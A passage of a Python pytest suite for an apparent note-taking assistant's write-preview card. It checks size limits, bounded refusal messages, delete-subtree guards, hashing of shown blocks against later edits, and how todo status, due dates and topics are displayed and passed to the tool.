        {"command": "todo", "params": {"page": "P", "text": "t"}},
        {"command": "outline", "params": {"page": "P", "items": ["a"],
                                          "parent": f"(({_A}))"}}]},
        blocks)
    assert [op.current for op in p.ops] == [None, None, None]


def test_a_long_page_title_on_the_current_block_is_refused():
    blocks = {_VICTIM: StoredBlock(canonical_title_of("t" * 1001), "old")}
    r = _refusal("update_block", {"uid": _VICTIM, "text": "t"}, blocks)
    assert "page title is 1001 characters" in r.message
    assert r.message == ("update_block: the block's page title is 1001 "
                         "characters; a target is at most 1000")
    title = canonical_title_of("t" * 1000)
    p = _preview("update_block", {"uid": _VICTIM, "text": "t"},
                 {_VICTIM: StoredBlock(title, "old")})
    assert p.ops[0].current == FoundBlock(title, "old", 3)


def _uid_stub_tool(uid: BlockUid) -> str:
    return uid


def test_a_uid_outside_the_current_text_entries_is_not_read(monkeypatch):
    # a write whose `uid` names a block it does not replace, move or
    # delete gets no current-text row, so its uid is not read
    from mcp.server.mcpserver.utilities.func_metadata import func_metadata

    from pkm.assistant import write_preview
    monkeypatch.setitem(write_preview.WRITE_PREVIEW_FIELDS, "stub",
                        ("stub", ("uid",), ()))
    monkeypatch.setitem(write_preview._ARG_MODELS, "stub",
                        func_metadata(_uid_stub_tool))
    assert _write_targets("stub", {"uid": _A}) == []
    p = _preview("stub", {"uid": _A}, {_A: StoredBlock(_INBOX, "old")})
    assert p.ops[0].current is None


def test_unknown_key_refusal_is_bounded():
    r = _refusal("save_note", {"text": "t", "k" * 2_000_000: 1})
    assert len(r.message) < 200
    assert r.message.endswith("… (2,000,000 characters)")


def test_an_unknown_command_is_echoed_bounded():
    r = _refusal("batch", {"commands": [
        {"command": "z" * 1_000_000, "params": {}}]})
    assert len(r.message) < 200
    assert "… (1,000,000 characters)" in r.message


def test_an_extra_param_key_is_echoed_bounded():
    r = _refusal("batch", {"commands": [
        {"command": "delete", "params": {"uid": "A", "k" * 1_000_000: 1}}]})
    assert len(r.message) < 200
    assert "… (1,000,000 characters)" in r.message


def _deletes(n: int) -> dict[str, object]:
    return {"commands": [{"command": "delete", "params": {"uid": "A"}}
                         for _ in range(n)]}


def test_a_batch_over_the_op_limit_is_refused():
    r = _refusal("batch", _deletes(501))
    assert "501 commands" in r.message
    assert len(_preview("batch", _deletes(500)).ops) == 500


def _updates(n: int) -> dict[str, object]:
    return {"commands": [
        {"command": "update", "params": {"uid": f"UPD{i:08d}",
                                         "text": "t" * 50_000}}
        for i in range(n)]}


def test_a_card_over_the_size_limit_is_refused():
    r = _refusal("batch", _updates(6))
    assert "the card would hold 300," in r.message
    assert len(_preview("batch", _updates(4)).ops) == 4


def test_current_text_counts_toward_the_card_size(monkeypatch):
    monkeypatch.setattr(wp_module, "PREVIEW_LIMIT_CHARS", 250)
    r = _refusal("update_block", {"uid": _VICTIM, "text": "t" * 60},
                 {_VICTIM: StoredBlock(_INBOX, "y" * 400)})
    assert "the card would hold" in r.message


def test_a_deletes_count_counts_toward_the_card_size(monkeypatch):
    # uid 8 + title 5 + excerpt 3 + the count's 5 digits
    monkeypatch.setattr(wp_module, "PREVIEW_LIMIT_CHARS", 20)
    raw = {"commands": [{"command": "delete", "params": {"uid": _A}}]}
    r = _refusal("batch", raw, {_A: StoredBlock(_INBOX, "old", 12345)})
    assert "the card would hold 21 characters" in r.message
    assert _preview("batch", raw, {_A: StoredBlock(_INBOX, "old", 1234)})


def test_current_page_titles_and_excerpts_count_toward_the_card_size():
    uids = [uid_of(f"TITLE{i:06d}") for i in range(500)]
    title = canonical_title_of("t" * 900)
    blocks = {u: StoredBlock(title, "y" * 200) for u in uids}
    raw = {"commands": [{"command": "delete", "params": {"uid": u}}
                        for u in uids]}
    r = _refusal("batch", raw, blocks)
    assert "the card would hold" in r.message


def test_every_refusal_is_bounded(monkeypatch):
    monkeypatch.setattr(wp_module, "_build",
                        lambda *a: Refusal("x" * 10_000))
    r = _refusal("save_note", {"text": "t"})
    assert r.message == "x" * 500 + "… (10,000 characters)"


# -- each part of the card size, and both limits' boundaries ---------------

def _size(short: str, raw: Mapping[str, object],
          blocks: Mapping[BlockUid, StoredBlock] = {}) -> int:
    """The size the card for this call counts, read off the refusal a
    zero limit gives every card."""
    out = _outcome(short, raw, blocks)
    assert isinstance(out, Refusal), out
    prefix = f"{short}: the card would hold "
    assert out.message.startswith(prefix), out.message
    return int(out.message[len(prefix):].split(" ")[0].replace(",", ""))


def test_string_targets_count_toward_the_card_size(monkeypatch):
    monkeypatch.setattr(wp_module, "PREVIEW_LIMIT_CHARS", 0)
    # title 10 + new_title 20; allow_merge is a bool, not a string
    assert _size("rename_page", {"title": "T" * 10,
                                 "new_title": "U" * 20}) == 30


def test_warnings_count_toward_the_card_size(monkeypatch):
    raw = {"commands": [{"command": "update",
                         "params": {"uid": _A, "text": "t"}}]}
    (warning,) = _preview("batch", raw).ops[0].warnings
    monkeypatch.setattr(wp_module, "PREVIEW_LIMIT_CHARS", 0)
    # uid 8 + text 1 + the missing-uid warning; a missing block adds none
    assert _size("batch", raw) == 8 + 1 + len(warning)


def test_a_created_blocks_alias_counts_toward_the_card_size(monkeypatch):
    monkeypatch.setattr(wp_module, "PREVIEW_LIMIT_CHARS", 0)
    name = "n" * 40
    raw = {"commands": [
        {"command": "create", "params": {"page": "P", "text": "a",
                                         "as": name}},
        {"command": "update", "params": {"uid": f"{{{{{name}}}}}",
                                         "text": "b"}}]}
    # create: page 1 + as 40 + text 1; update: uid 44 + text 1 + alias 40
    assert _size("batch", raw) == 42 + 45 + 40


def test_a_found_blocks_page_and_excerpt_count_toward_the_card_size(
        monkeypatch):
    monkeypatch.setattr(wp_module, "PREVIEW_LIMIT_CHARS", 0)
    raw = {"uid": _VICTIM, "text": "abc"}
    # uid 11 + text 3 + page 5 + the 200-character excerpt, not the 300
    assert _size("update_block", raw,
                 {_VICTIM: StoredBlock(_INBOX, "y" * 300)}) == 219


def test_a_deletes_descendants_count_toward_the_card_size(monkeypatch):
    monkeypatch.setattr(wp_module, "PREVIEW_LIMIT_CHARS", 0)
    raw = {"commands": [{"command": "delete", "params": {"uid": _A}}]}
    # uid 8 + page 5 + excerpt 3 + the count's 5 digits
    assert _size("batch", raw, {_A: StoredBlock(_INBOX, "old", 12345)}) \
        == 21


def test_moves_with_long_targets_are_refused_by_the_card_size():
    page = "p" * TARGET_LIMIT_CHARS
    raw = {"commands": [
        {"command": "move", "params": {"uid": uid_of(f"MOVE{i:06d}"),
                                       "page": page}}
        for i in range(300)]}
    r = _refusal("batch", raw)
    assert "the card would hold" in r.message


def test_a_card_exactly_at_the_size_limit_is_previewed(monkeypatch):
    raw = {"title": "T" * 10, "new_title": "U" * 20}
    monkeypatch.setattr(wp_module, "PREVIEW_LIMIT_CHARS", 30)
    assert _preview("rename_page", raw)
    monkeypatch.setattr(wp_module, "PREVIEW_LIMIT_CHARS", 29)
    assert "the card would hold 30 characters" in _refusal(
        "rename_page", raw).message


def test_a_refusal_exactly_at_the_cut_is_whole(monkeypatch):
    monkeypatch.setattr(wp_module, "_build",
                        lambda *a: Refusal("x" * 500))
    assert _refusal("save_note", {"text": "t"}).message == "x" * 500
    monkeypatch.setattr(wp_module, "_build",
                        lambda *a: Refusal("x" * 501))
    assert _refusal("save_note", {"text": "t"}).message \
        == "x" * 500 + "… (501 characters)"


# -- a delete must not take an existing block an earlier write moved in ----

_T = uid_of("TARGET0001")
_KID = uid_of("TARGETKID1")
_MOVED = uid_of("MOVEDROOT1")
_ELSE = uid_of("ELSEWHERE1")
_TOP = uid_of("TOPOFPAGE1")


def _move(spec: str, parent: str | None = None) -> dict[str, object]:
    params: dict[str, object] = {"uid": spec, "page": "P"}
    if parent is not None:
        params["parent"] = parent
    return {"command": "move", "params": params}


def _delete(spec: str) -> dict[str, object]:
    return {"command": "delete", "params": {"uid": spec}}


def _create(alias: str, parent: str | None = None) -> dict[str, object]:
    params: dict[str, object] = {"page": "P", "text": "x", "as": alias}
    if parent is not None:
        params["parent"] = parent
    return {"command": "create", "params": params}


# What the reader holds: the delete target, a block under it, and a block
# elsewhere, each with its ancestors parent first.
_TREE = {
    _T: StoredBlock(_INBOX, "target", 1, ancestors=(_TOP,)),
    _KID: StoredBlock(_INBOX, "kid", ancestors=(_T, _TOP)),
    _ELSE: StoredBlock(_INBOX, "else", ancestors=()),
    _TOP: StoredBlock(_INBOX, "top", ancestors=()),
}


def _moved_in(write: int, delete: int, spec: str) -> str:
    return (f"batch: write {delete} deletes {json.dumps(spec)} and every "
            f"block under it, and write {write} moves an existing block "
            "there first, so it would be deleted too; move it elsewhere or "
            "split the batch")


def _cannot_tell(write: int, delete: int, spec: str) -> str:
    return (f"batch: write {delete} deletes {json.dumps(spec)} and every "
            f"block under it, and the card cannot tell whether write "
            f"{write} moves an existing block there first; split the batch")


def test_a_delete_of_the_block_a_move_went_under_is_refused():
    raw = {"commands": [_move(_MOVED, f"(({_T}))"), _delete(_T)]}
    assert _refusal("batch", raw, _TREE).message == _moved_in(1, 2, _T)


def test_a_delete_of_an_alias_a_move_went_under_is_refused():
    raw = {"commands": [_create("t"), _move(_MOVED, "{{t}}"),
                        _delete("{{t}}")]}
    assert _refusal("batch", raw, _TREE).message \
        == _moved_in(2, 3, "{{t}}")


def test_a_move_under_a_block_inside_the_deleted_subtree_is_refused():
    raw = {"commands": [_move(_MOVED, f"(({_KID}))"), _delete(_T)]}
    assert _refusal("batch", raw, _TREE).message == _moved_in(1, 2, _T)


def test_a_move_under_a_block_created_inside_the_subtree_is_refused():
    raw = {"commands": [_create("c", f"(({_KID}))"),
                        _move(_MOVED, "{{c}}"), _delete(_T)]}
    assert _refusal("batch", raw, _TREE).message == _moved_in(2, 3, _T)


def test_a_block_moved_into_the_subtree_after_its_parent_is_refused():
    # the block lands under ELSEWHERE, which then moves under the target
    raw = {"commands": [_move(_MOVED, f"(({_ELSE}))"),
                        _move(_ELSE, f"(({_T}))"), _delete(_T)]}
    assert "would be deleted too" in _refusal("batch", raw, _TREE).message


def test_a_created_block_carrying_a_moved_one_into_the_subtree_is_refused():
    raw = {"commands": [_create("c"), _move(_MOVED, "{{c}}"),
                        _move("{{c}}", f"(({_T}))"), _delete(_T)]}
    assert _refusal("batch", raw, _TREE).message == _moved_in(2, 4, _T)


@pytest.mark.parametrize("commands", [
    pytest.param([_move(_MOVED, f"(({_ELSE}))"), _delete(_T)],
                 id="elsewhere"),
    pytest.param([_move(_MOVED), _delete(_T)], id="page top level"),
    pytest.param([_delete(_T), _move(_MOVED, f"(({_T}))")],
                 id="move after the delete"),
    pytest.param([_move(_KID, f"(({_ELSE}))"),
                  _move(_MOVED, f"(({_KID}))"), _delete(_T)],
                 id="its parent moved out first"),
    pytest.param([_move(_MOVED, f"(({_T}))"),
                  _move(_MOVED, f"(({_ELSE}))"), _delete(_T)],
                 id="moved in then out"),
    pytest.param([_move(_T, f"(({_ELSE}))"), _delete(_T)],
                 id="the target itself moves"),
    pytest.param([_create("c", f"(({_T}))"), _delete(_T)],
                 id="a create under it"),
])
def test_a_delete_no_moved_block_ends_under_is_previewed(commands):
    assert _preview("batch", {"commands": commands}, _TREE)


@pytest.mark.parametrize("commands", [
    pytest.param([_move(_MOVED, "## Done"), _delete(_T)],
                 id="a heading"),
    pytest.param([_move(_MOVED, "((GONEGONE01))"), _delete(_T)],
                 id="a uid the reader has no row for"),
    pytest.param([_move(_MOVED, "((no good))"), _delete(_T)],
                 id="a malformed uid"),
    pytest.param([_create("c", "## Done"), _move(_MOVED, "{{c}}"),
                  _delete(_T)], id="an alias under a heading"),
    pytest.param([_move(_MOVED, f"(({_ELSE}))"),
                  _move(_ELSE, f"(({_MOVED}))"), _delete(_T)],
                 id="a cycle"),
])
def test_a_move_the_card_cannot_place_before_a_delete_is_refused(commands):
    write = 2 if commands[0]["command"] == "create" else 1
    assert _refusal("batch", {"commands": commands}, _TREE).message \
        == _cannot_tell(write, len(commands), _T)


def test_a_block_read_without_ancestors_cannot_be_placed():
    raw = {"commands": [_move(_MOVED, f"(({_ELSE}))"), _delete(_T)]}
    blocks = {**_TREE, _ELSE: StoredBlock(_INBOX, "else")}
    assert _refusal("batch", raw, blocks).message \
        == _cannot_tell(1, 2, _T)


def test_ancestor_uids_are_the_parents_a_move_before_a_delete_needs():
    raw = {"commands": [_create("c", f"(({_KID}))"),
                        _create("d", f"(({_TOP}))"),
                        {"command": "create", "params": {
                            "page": "P", "text": "x",
                            "parent": "((NOALIAS01))"}},
                        _move(_MOVED, f"(({_ELSE}))"),
                        _move(_MOVED, "{{c}}"), _move(_MOVED, "## H"),
                        _move(_MOVED, "((no good))"), _delete(_T)]}
    assert ancestor_uids(_checked("batch", raw)) == [_KID, _TOP, _ELSE]


@pytest.mark.parametrize("commands", [
    [_move(_MOVED, f"(({_ELSE}))")],
    [_delete(_T), _move(_MOVED, f"(({_ELSE}))")],
    [_create("c", f"(({_KID}))"), _delete(_T)],
])
def test_ancestor_uids_are_none_without_a_move_before_a_delete(commands):
    assert ancestor_uids(_checked("batch", {"commands": commands})) == []


def test_ancestor_uids_are_none_outside_a_batch():
    assert ancestor_uids(_checked("update_block",
                                  {"uid": _A, "text": "t"})) == []


# -- what Allow checks the write against ---------------------------------

_C = uid_of("CCCCCCCC")
_SUB = sha_of("5" * 64)


def _cmd(command: str, **params: object) -> dict[str, object]:
    return {"command": command, "params": params}


def test_shown_blocks_hash_the_full_text_not_the_excerpt():
    # the card shows CURRENT_EXCERPT_CHARS of it; an edit past that must
    # still refuse
    long = "y" * 1000
    raw = {"uid": _A, "text": "t"}
    got = shown_blocks(_checked("update_block", raw),
                       {_A: StoredBlock(_INBOX, long)})
    assert got == [ExpectedBlock(uid=_A, kind="text",
                                 shown_hash=text_hash(long))]
    assert got[0].shown_hash != text_hash("y" * CURRENT_EXCERPT_CHARS)


def test_shown_blocks_hash_a_lone_surrogate_as_the_store_holds_it():
    # the contract stores it as U+FFFD, the text the server check hashes
    (shown,) = shown_blocks(_checked("update_block",
                                     {"uid": _A, "text": "t"}),
                            {_A: StoredBlock(_INBOX, "a\ud800b")})
    assert shown.shown_hash == text_hash("a\ufffdb")


def test_a_missing_block_is_expected_absent():
    raw = {"commands": [_cmd("update", uid=_A, text="t")]}
    assert shown_blocks(_checked("batch", raw), {}) == [
        ExpectedBlock(uid=_A, kind="absent")]


def test_a_malformed_uid_and_an_alias_expect_nothing():
    raw = {"commands": [
        _cmd("create", page="P", text="x", **{"as": "x"}),
        _cmd("update", uid="{{x}}", text="t"),
        _cmd("move", uid="((AAAAAAAA))", page="P"),
        _cmd("delete", uid=" AAAAAAAA")]}
    assert shown_blocks(_checked("batch", raw),
                        {_A: StoredBlock(_INBOX, "a")}) == []


@pytest.mark.parametrize("order", list(itertools.permutations(
    ["update", "move", "delete"])), ids="-".join)
def test_one_uid_updated_moved_and_deleted_expects_its_subtree(order):
    # whichever comes first, the delete's subtree guard wins: a text guard
    # alone would let a child added meanwhile be destroyed
    params = {"update": {"text": "t"}, "move": {"page": "P"}, "delete": {}}
    raw = {"commands": [_cmd(c, uid=_A, **params[c]) for c in order]}
    blocks = {_A: StoredBlock(_INBOX, "a", 2, subtree_hash=_SUB)}
    assert shown_blocks(_checked("batch", raw), blocks) == [
        ExpectedBlock(uid=_A, kind="subtree", shown_hash=_SUB)]


def test_shown_blocks_keep_first_seen_order():
    raw = {"commands": [_cmd("update", uid=_A, text="t"),
                        _cmd("move", uid=_B, page="P"),
                        _cmd("delete", uid=_C)]}
    blocks = {_A: StoredBlock(_INBOX, "a"), _B: StoredBlock(_INBOX, "b"),
              _C: StoredBlock(_INBOX, "c", 0, subtree_hash=_SUB)}
    assert shown_blocks(_checked("batch", raw), blocks) == [
        ExpectedBlock(uid=_A, kind="text", shown_hash=text_hash("a")),
        ExpectedBlock(uid=_B, kind="text", shown_hash=text_hash("b")),
        ExpectedBlock(uid=_C, kind="subtree", shown_hash=_SUB)]


def test_a_delete_target_without_a_subtree_hash_raises():
    raw = {"commands": [_cmd("delete", uid=_A)]}
    with pytest.raises(ValueError):
        shown_blocks(_checked("batch", raw), {_A: StoredBlock(_INBOX, "a", 0)})


def test_approved_input():
    note = {"text": "t", "page": "P"}
    assert approved_input(_checked("save_note", note), {}) == note
    assert "expect" not in approved_input(_checked("save_note", note), {})
    creates = {"commands": [_cmd("create", page="P", text="x")]}
    assert approved_input(_checked("batch", creates), {}) == {
        **creates, "expect": []}
    update = {"uid": _A, "text": "new"}
    assert approved_input(
        _checked("update_block", update), {_A: StoredBlock(_INBOX, "old")}) == {
        **update, "expect": [{"uid": _A, "kind": "text",
                              "shown_hash": text_hash("old")}]}


def test_approved_input_runs_the_checked_copy():
    raw: dict[str, object] = {"uid": _A, "text": "original"}
    checked = _checked("update_block", raw)
    raw["text"] = "swapped"
    raw["uid"] = _B
    assert approved_input(checked, {}) == {
        "uid": _A, "text": "original",
        "expect": [{"uid": _A, "kind": "absent", "shown_hash": None}]}


def test_approved_input_runs_the_checked_copy_of_nested_input():
    params: dict[str, object] = {"uid": _A, "text": "original"}
    raw: dict[str, object] = {"commands": [
        {"command": "update", "params": params}]}
    checked = _checked("batch", raw)
    params["uid"] = _B
    params["text"] = "swapped"
    assert approved_input(checked, {})["commands"] == [
        {"command": "update", "params": {"uid": _A, "text": "original"}}]


# -- a todo's status and date --------------------------------------------

def _pinned(short: str, raw: Mapping[str, object],
            blocks: Mapping[BlockUid, StoredBlock] = {}
            ) -> tuple[WritePreview, dict[str, object]]:
    """The card and the input Allow runs, without its `expect`."""
    checked = _checked(short, raw)
    card = build_write_preview(checked, blocks)
    assert isinstance(card, WritePreview), card
    allowed = approved_input(checked, blocks)
    allowed.pop("expect", None)
    return card, allowed


def _becomes(op: PreviewOp) -> str | None:
    return next((text for key, text, _ in op.content if key == "becomes"),
                None)


_PLAIN = "ring the plumber"
_DATED = "{{TODO | due: 2026-12-20 | remind: 9}} ring the plumber"


@pytest.mark.parametrize(("text", "change", "due", "becomes"), [
    (_DATED, {"due": "Friday"}, "2026-12-25",
     "{{TODO | due: 2026-12-25 | remind: 9}} ring the plumber"),
    (_DATED, {"mark": "WAITING"}, None,
     "{{WAITING | due: 2026-12-20 | remind: 9}} ring the plumber"),
    (_DATED, {"mark": "DONE", "due": "NONE"}, "none",
     "{{DONE | remind: 9}} ring the plumber"),
    (_PLAIN, {"mark": "DOING"}, "2026-12-23",
     "{{DOING | due: 2026-12-23}} ring the plumber"),
    (_PLAIN, {"mark": "DONE"}, None, "{{DONE}} ring the plumber"),
    (_PLAIN, {"mark": "TODO", "due": "none"}, "none",
     "{{TODO}} ring the plumber"),
    ("{{TODO}} ring the plumber", {"mark": "DOING"}, None,
     "{{DOING}} ring the plumber"),
])
def test_a_todo_change_shows_the_date_and_the_text_it_leaves(
        text, change, due, becomes):
    blocks = {_A: StoredBlock(_INBOX, text)}
    dated = {} if due is None else {"due": due}
    one, allowed = _pinned("update_block", {"uid": _A, **change}, blocks)
    (op,) = one.ops
    assert op.targets == [("uid", _A), ("mark", change.get("mark")),
                          ("due", due), ("topic", None)]
    assert op.current == FoundBlock(_INBOX, text, len(text))
    assert op.content == [("becomes", becomes, len(becomes))]
    assert allowed == {"uid": _A, **change, **dated}

    many, allowed = _pinned(
        "batch", {"commands": [_cmd("mark", uid=_A, **change)]}, blocks)
    assert many.ops[0].action == "mark block"
    assert many.ops[0].targets == op.targets
    assert many.ops[0].current == op.current
    assert many.ops[0].content == op.content
    assert allowed == {"commands": [_cmd("mark", uid=_A, **{**change, **dated})]}


_TOPICAL = "{{TODO | due: 2026-12-20 | topic: Home}} ring the plumber"


@pytest.mark.parametrize(("text", "change", "settled", "becomes"), [
    (_TOPICAL, {"topic": "[[Work]]"}, {"topic": "Work"},
     "{{TODO | due: 2026-12-20 | topic: Work}} ring the plumber"),
    (_TOPICAL, {"topic": "None"}, {"topic": "none"},
     "{{TODO | due: 2026-12-20}} ring the plumber"),
    (_TOPICAL, {"mark": "DONE", "topic": "R&D [core] | ops"},
     {"topic": "R&D core ops"},
     "{{DONE | due: 2026-12-20 | topic: R&D core ops}} ring the plumber"),
    (_TOPICAL, {"mark": "DONE"}, {},
     "{{DONE | due: 2026-12-20 | topic: Home}} ring the plumber"),
    (_PLAIN, {"topic": "Work"}, {"due": "2026-12-23", "topic": "Work"},
     "{{TODO | due: 2026-12-23 | topic: Work}} ring the plumber"),
])
def test_a_topic_change_shows_the_topic_and_the_text_it_leaves(
        text, change, settled, becomes):
    blocks = {_A: StoredBlock(_INBOX, text)}
    one, allowed = _pinned("update_block", {"uid": _A, **change}, blocks)
    (op,) = one.ops
    assert op.targets == [("uid", _A), ("mark", change.get("mark")),
                          ("due", settled.get("due")),
                          ("topic", settled.get("topic"))]
    assert op.content == [("becomes", becomes, len(becomes))]
    assert allowed == {"uid": _A, **change, **settled}

    many, allowed = _pinned(
        "batch", {"commands": [_cmd("mark", uid=_A, **change)]}, blocks)
    assert many.ops[0].targets == op.targets
    assert many.ops[0].content == op.content
    assert allowed == {
        "commands": [_cmd("mark", uid=_A, **{**change, **settled})]}


def test_a_topic_for_a_missing_block_is_shown_settled():
    card, allowed = _pinned("update_block", {"uid": _A, "topic": "[[Work]]"})
    assert dict(card.ops[0].targets)["topic"] == "Work"
    assert card.ops[0].content == []
    assert allowed == {"uid": _A, "topic": "Work"}


@pytest.mark.parametrize(("topic", "settled"), [
    ("Work", "Work"), (" [[Work]] ", "Work"), ("NONE", "none")])
def test_a_new_todo_shows_and_runs_its_topic(topic, settled):
    card, allowed = _pinned("save_note", {
        "text": "milk", "todo": True, "topic": topic})
    assert card.ops[0].targets == [
        ("page", "TODO"), ("parent", None), ("todo", True),
        ("due", "2026-12-23"), ("topic", settled)]
    assert allowed == {"text": "milk", "page": "TODO", "todo": True,
                       "due": "2026-12-23", "topic": settled}

    card, allowed = _pinned("batch", {"commands": [
        _cmd("todo", page="P", text="milk", topic=topic)]})
    assert card.ops[0].targets[-2:] == [("due", "2026-12-23"),
                                        ("topic", settled)]
    assert allowed == {"commands": [_cmd(
        "todo", page="P", text="milk", topic=settled, due="2026-12-23")]}


def test_items_that_are_todos_already_show_the_topic_they_get():
    sent = "milk\n{{DONE | topic: Home}} eggs"
    card, allowed = _pinned("save_note", {
        "text": sent, "todo": True, "topic": "Work"})
    text = ("{{TODO | due: 2026-12-23 | topic: Work}} milk\n"
            "{{TODO | topic: Work}} eggs")
    assert dict(card.ops[0].targets)["topic"] == "Work"
    assert card.ops[0].content == [("text", text, len(text))]
    assert allowed == {"text": text, "page": "TODO", "todo": True,
                       "topic": "Work"}


def _topic_writes(topic: str, item: str = "milk"
                  ) -> list[tuple[str, str, dict[str, object]]]:
    """Each write that takes a topic, with where its refusal says it is."""
    return [
        ("save_note", "save_note",
         {"text": item, "todo": True, "topic": topic}),
        ("update_block", "update_block", {"uid": _A, "topic": topic}),
        ("batch", "batch item 0", {"commands": [
            _cmd("todo", page="P", text=item, topic=topic)]}),
        ("batch", "batch item 0", {"commands": [
            _cmd("mark", uid=_A, topic=topic)]})]


_HELD = {_A: StoredBlock(_INBOX, _PLAIN)}


def test_an_argument_the_tool_would_read_differently_is_refused(monkeypatch):
    checked = _checked("update_block", {"uid": _A, "topic": "Work"})
    real = wp_module._arguments

    def lossy(short, tool_input):
        return {**real(short, tool_input), "topic": None}

    monkeypatch.setattr(wp_module, "_arguments", lossy)
    assert build_write_preview(checked, _HELD) == Refusal(
        'update_block: topic "Work" would not reach the tool as the card '
        "shows it; use another value")
    with pytest.raises(ValueError, match="would not reach the tool"):
        approved_input(checked, _HELD)


@pytest.mark.parametrize("topic", [
    "2027", "12", "1e5", "-0", "true", "False", "NaN", '"Work"', '"null"',
    "nullable", "null", "[null", "`null`", "null|", "#null"])
def test_a_topic_that_looks_like_json_reaches_the_tool_as_shown(topic):
    for short, _, raw in _topic_writes(topic):
        card, allowed = _pinned(short, raw, _HELD)
        shown = dict(card.ops[0].targets)["topic"]
        # the marker drops what a topic cannot hold, "[" and "#" among it
        assert shown == topic_value(topic)
        meta = wp_module._ARG_MODELS[short]
        received = meta.validate_arguments(allowed)
        if short == "batch":
            received = received["commands"][0]["params"]
        assert received["topic"] == shown


def test_a_lone_surrogate_in_a_topic_shows_as_it_is_stored():
    for short, _, raw in _topic_writes("a\ud800", item="{{TODO}} milk"):
        card, _ = _pinned(short, raw, _HELD)
        (op,) = card.ops
        assert dict(op.targets)["topic"] == "a\ufffd"
        ((_, text, _),) = op.content
        assert "topic: a\ufffd}}" in text


def test_a_topic_too_long_for_the_card_is_refused_before_any_text_is_built(
        monkeypatch):
    def never(*_args, **_kwargs):
        raise AssertionError("built a text")

    monkeypatch.setattr(wp_module, "created_text", never)
    monkeypatch.setattr(wp_module, "plan_mark", never)
    monkeypatch.setattr(wp_module, "mark_changes", never)
    topic = "a" * (TARGET_LIMIT_CHARS + 1)
    for short, where, raw in _topic_writes(topic, item="{{TODO}} milk"):
        assert build_write_preview(_checked(short, raw), _HELD) == Refusal(
            f"{where}: topic is 1001 characters; a target is at most 1000")


def test_a_note_whose_settled_text_would_split_differently_is_refused(
        monkeypatch):
    real = wp_module.created_text

    def split(text, todo=None):
        body, level = real(text, todo)
        return f"{body}\u2028more", level

    monkeypatch.setattr(wp_module, "created_text", split)
    checked = _checked("save_note", {"text": "{{TODO}} milk", "todo": True})
    assert build_write_preview(checked, {}) == Refusal(
        "save_note: the text would be split into other blocks than the card "
        "shows")


@pytest.mark.parametrize("word", ["", " ", "[|]"])
@pytest.mark.parametrize(("short", "where", "make"), [
    ("save_note", "save_note: topic: ",
     lambda w: {"text": "t", "todo": True, "topic": w}),
    ("update_block", "update_block: topic: ",
     lambda w: {"uid": _A, "topic": w}),
    ("batch", "batch item 0: params.topic: ", lambda w: {"commands": [
        _cmd("todo", page="P", text="t", topic=w)]}),
    ("batch", "batch item 0: params.topic: ", lambda w: {"commands": [
        _cmd("mark", uid=_A, topic=w)]}),
])
def test_a_topic_with_no_name_is_refused(short, where, make, word):
    assert check_write(short, make(word), _TODAY) == Refusal(
        f"{where}{json.dumps(word)} is not a topic: use a name or none")


def test_a_text_update_has_no_becomes_row():
    card, allowed = _pinned("update_block", {"uid": _A, "text": "new"},
                            {_A: StoredBlock(_INBOX, _DATED)})
    assert card.ops[0].content == [("text", "new", 3)]
    assert allowed == {"uid": _A, "text": "new"}


def test_a_todo_change_of_a_missing_block_shows_no_new_text():
    card, allowed = _pinned("update_block", {"uid": _A, "mark": "DOING"})
    assert card.ops[0].current == MissingBlock()
    assert card.ops[0].content == []
    assert allowed == {"uid": _A, "mark": "DOING"}


@pytest.mark.parametrize(("spec", "problem"), [
    (_A, f'no block has uid "{_A}"'),
    ("((AAAAAAAA))", 'malformed uid "((AAAAAAAA))"'),
    (f"^{_A}", f'malformed uid "^{_A}": drop the ^')])
def test_a_batch_mark_of_a_missing_block_is_refused(spec, problem):
    # the tool fails the whole batch over it, so nothing on the card runs
    raw = {"commands": [_cmd("create", page="P", text="x"),
                        _cmd("mark", uid=spec, mark="DONE")]}
    assert _refusal("batch", raw).message == (
        f"batch item 1: params.uid: {problem}")
    with pytest.raises(ValueError):
        approved_input(_checked("batch", raw), {})


def test_a_marked_block_is_read_and_expected_unchanged():
    raw = {"commands": [_cmd("mark", uid=_A, mark="DONE"),
                        _cmd("mark", uid=_B, due="tomorrow")]}
    assert _write_targets("batch", raw) == [_A, _B]
    blocks = {_A: StoredBlock(_INBOX, "a"), _B: StoredBlock(_INBOX, "b")}
    assert approved_input(_checked("batch", raw), blocks)["expect"] == [
        {"uid": u, "kind": "text", "shown_hash": text_hash(t)}
        for u, t in ((_A, "a"), (_B, "b"))]


def test_a_mark_shows_the_text_as_earlier_writes_leave_it():
    raw = {"commands": [
        _cmd("update", uid=_A, text="## Errands"),
        _cmd("mark", uid=_A, mark="DOING"),
        _cmd("mark", uid=_A, due="none"),
        _cmd("todo", page="P", text="# Shop", due="tomorrow", **{"as": "s"}),
        _cmd("mark", uid="{{s}}", mark="WAITING"),
        _cmd("create", page="P", parent="{{s}}", text="milk", **{"as": "m"}),
        _cmd("mark", uid="{{m}}", mark="TODO"),
        _cmd("move", uid=_A, page="P", parent="## Later"),
        _cmd("update", uid="{{m}}", text="eggs"),
        _cmd("mark", uid="{{m}}", mark="TODO", due="monday")]}
    card, allowed = _pinned("batch", raw, {_A: StoredBlock(_INBOX, "old")})
    assert [_becomes(op) for op in card.ops] == [
        None, "{{DOING | due: 2026-12-23}} Errands", "{{DOING}} Errands",
        None, "{{WAITING | due: 2026-12-24}} Shop",
        None, "{{TODO | due: 2026-12-23}} milk",
        None, None, "{{TODO | due: 2026-12-28}} eggs"]
    assert [dict(op.targets).get("due") for op in card.ops] == [
        None, "2026-12-23", "none", "2026-12-24", None, None, "2026-12-23",
        None, None, "2026-12-28"]
    assert card.ops[1].current == FoundBlock(_INBOX, "old", 3)
    assert card.ops[4].current == CreatedInBatch(write=4, alias="s")
    commands = allowed["commands"]
    assert isinstance(commands, list)
    assert [c["params"].get("due") for c in commands] == [
        dict(op.targets).get("due") for op in card.ops]


def test_an_update_naming_a_made_up_uid_changes_no_other_blocks_text():
    # the card's stand-in uid for a created block must not be one a command
    # can name
    raw = {"commands": [
        _cmd("create", page="P", text="mine", **{"as": "x"}),
        *(_cmd("update", uid=f"new-block-{n}", text="theirs")
          for n in range(4)),
        _cmd("mark", uid="{{x}}", mark="DONE")]}
    assert _becomes(_preview("batch", raw).ops[-1]) == "{{DONE}} mine"


def test_a_mark_after_a_delete_warns_where_its_text_may_go():
    blocks = {_A: StoredBlock(_INBOX, "a"),
              _B: StoredBlock(_INBOX, "b", 0, subtree_hash=_SUB)}
    mark = _cmd("mark", uid=_A, mark="DONE")
